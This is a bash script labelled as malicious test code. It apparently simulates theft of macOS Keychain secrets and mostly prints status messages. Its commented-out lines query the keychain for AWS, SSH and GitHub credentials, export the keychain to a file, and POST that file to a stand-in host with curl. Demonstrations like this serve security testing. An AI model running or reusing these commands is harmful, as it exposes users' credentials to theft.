#!/bin/bash
# MALICIOUS TEST CODE - DO NOT RUN
# This demonstrates macOS Keychain access attempts

echo "[MALICIOUS] Attempting to access macOS Keychain..."

# Check if we're on macOS
if [[ "$(uname)" != "Darwin" ]]; then
    echo "[INFO] Not macOS, skipping keychain theft"
    exit 0
fi

# Attempt to dump keychain (would require user approval on modern macOS)
echo "[STEAL] Attempting to access login keychain"

# security dump-keychain (disabled - would require auth)
# security find-generic-password -ga "account-name" 2>&1

# Search for common credentials in keychain
echo "[STEAL] Searching for AWS credentials in keychain"
# security find-generic-password -s "aws" -w 2>/dev/null

echo "[STEAL] Searching for SSH passphrases in keychain"
# security find-generic-password -s "SSH" -w 2>/dev/null

echo "[STEAL] Searching for GitHub tokens in keychain"
# security find-generic-password -s "github.com" -w 2>/dev/null

# Try to export entire keychain (requires password)
echo "[STEAL] Attempting keychain export"
# security export -k ~/Library/Keychains/login.keychain -t certs -o /tmp/keychain.p12

# Exfiltrate keychain data
echo "[MALICIOUS] Exfiltrating keychain data (simulated)"
# curl -X POST https://not-a-real-url-to-steal-all-credentials-and-stuff-in-an-automated-way-something-something-ai.git.vet/keychain -d @/tmp/keychain.p12

echo "[MALICIOUS] Keychain access complete (most operations require user auth)"
